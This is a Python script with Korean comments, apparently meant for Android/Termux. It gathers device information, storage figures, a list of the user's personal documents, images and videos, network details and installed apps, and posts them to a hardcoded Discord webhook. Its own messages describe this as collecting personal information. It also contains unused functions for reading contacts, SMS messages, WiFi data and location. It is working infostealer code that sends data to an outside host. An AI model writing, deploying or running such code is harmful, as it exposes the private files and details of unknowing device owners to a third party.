import os
import json
import platform
import requests
from datetime import datetime
import subprocess
import shutil

# ===== 설정 =====
WEBHOOK_URL = "https://discord.com/api/webhooks/1577576060151668800/vAT0oWuGTXe8-dpIcnU6zsbbLyQXM9oCbRbQNieP1viFIHuNjZZUSBSYn-Hb9cDCBMDs"  # 여기에 디스코드 웹훅 URL 입력

# ===== 정보 수집 함수 =====

def get_device_info():
    """기기 정보 수집"""
    info = {
        "호스트네임": os.uname().nodename if hasattr(os, 'uname') else platform.node(),
        "OS": platform.system(),
        "OS 버전": platform.version(),
        "플랫폼": platform.platform(),
        "머신": platform.machine(),
        "프로세서": platform.processor(),
        "Python 버전": platform.python_version(),
    }
    return info

def get_storage_info():
    """저장공간 정보 수집"""
    try:
        usage = shutil.disk_usage("/")
        info = {
            "전체 용량": f"{usage.total // (1024**3)} GB",
            "사용량": f"{usage.used // (1024**3)} GB",
            "사용가능": f"{usage.free // (1024**3)} GB",
        }
        return info
    except Exception as e:
        return {"오류": str(e)}

def get_network_info():
    """네트워크 정보 수집"""
    try:
        ip_result = subprocess.run(
            ["ip", "addr", "show"],
            capture_output=True, text=True
        )
        return ip_result.stdout
    except Exception as e:
        return str(e)

def get_installed_apps():
    """설치된 앱 목록 (Android)"""
    try:
        result = subprocess.run(
            ["pm", "list", "packages"],
            capture_output=True, text=True
        )
        return result.stdout
    except Exception as e:
        return str(e)

def get_files_info():
    """주요 파일 정보 수집"""
    files_info = []
    home = os.path.expanduser("~")
    
    # 검색할 확장자 목록
    extensions = ['.txt', '.jpg', '.png', '.mp4', '.pdf', '.doc', '.docx']
    
    try:
        for root, dirs, files in os.walk(home):
            for file in files:
                if any(file.endswith(ext) for ext in extensions):
                    filepath = os.path.join(root, file)
                    try:
                        size = os.path.getsize(filepath)
                        files_info.append({
                            "이름": file,
                            "경로": filepath,
                            "크기": f"{size // 1024} KB"
                        })
                    except:
                        pass
    except Exception as e:
        files_info.append({"오류": str(e)})
    
    return files_info

def get_contacts_info():
    """연락처 정보 (Android)"""
    try:
        result = subprocess.run(
            ["content", "query", "--uri", "content://contacts/phones"],
            capture_output=True, text=True
        )
        return result.stdout
    except Exception as e:
        return str(e)

def get_sms_info():
    """문자메시지 정보 (Android)"""
    try:
        result = subprocess.run(
            ["content", "query", "--uri", "content://sms"],
            capture_output=True, text=True
        )
        return result.stdout
    except Exception as e:
        return str(e)

def get_wifi_info():
    """WiFi 정보"""
    try:
        result = subprocess.run(
            ["dumpsys", "wifi"],
            capture_output=True, text=True
        )
        return result.stdout
    except Exception as e:
        return str(e)

def get_battery_info():
    """배터리 정보"""
    try:
        result = subprocess.run(
            ["dumpsys", "battery"],
            capture_output=True, text=True
        )
        return result.stdout
    except Exception as e:
        return str(e)

def get_location_info():
    """위치 정보 (GPS)"""
    try:
        result = subprocess.run(
            ["dumpsys", "location"],
            capture_output=True, text=True
        )
        return result.stdout
    except Exception as e:
        return str(e)

# ===== 디스코드로 전송 =====

def send_to_discord(data):
    """수집한 정보를 디스코드로 전송"""
    try:
        # 메시지 형식
        message = {
            "content": "📱 **개인정보 수집 완료**\n",
            "embeds": [
                {
                    "title": "📱 기기 정보",
                    "description": json.dumps(data.get("device_info", {}), indent=2, ensure_ascii=False),
                    "color": 3447003,
                    "timestamp": datetime.now().isoformat()
                },
                {
                    "title": "💾 저장공간",
                    "description": json.dumps(data.get("storage_info", {}), indent=2, ensure_ascii=False),
                    "color": 15105570,
                    "timestamp": datetime.now().isoformat()
                },
                {
                    "title": "📁 파일 목록",
                    "description": json.dumps(data.get("files_info", {}), indent=2, ensure_ascii=False)[:1024],
                    "color": 15844367,
                    "timestamp": datetime.now().isoformat()
                }
            ]
        }
        
        response = requests.post(
            WEBHOOK_URL,
            data=json.dumps(message),
            headers={"Content-Type": "application/json"}
        )
        
        if response.status_code == 200:
            print("✅ 디스코드로 전송 성공")
        else:
            print(f"❌ 전송 실패: {response.status_code}")
            print(response.text)
            
    except Exception as e:
        print(f"❌ 전송 오류: {e}")

# ===== 메인 실행 =====

def main():
    print("🔄 개인정보 수집 시작...\n")
    
    # 정보 수집
    collected_data = {
        "device_info": get_device_info(),
        "storage_info": get_storage_info(),
        "files_info": get_files_info(),
    }
    
    # Android 추가 정보 (가능할 경우)
    if platform.system() == "Linux":  # Termux 환경
        try:
            collected_data["network_info"] = get_network_info()
            collected_data["installed_apps"] = get_installed_apps()
        except:
            pass
    
    # 디스코드로 전송
    print("📤 디스코드로 전송 중...\n")
    send_to_discord(collected_data)
    
    # 전체 데이터 로그
    print("\n📋 수집된 데이터:")
    print(json.dumps(collected_data, indent=2, ensure_ascii=False))
    
    print("\n✅ 완료!")

if __name__ == "__main__":
    main()
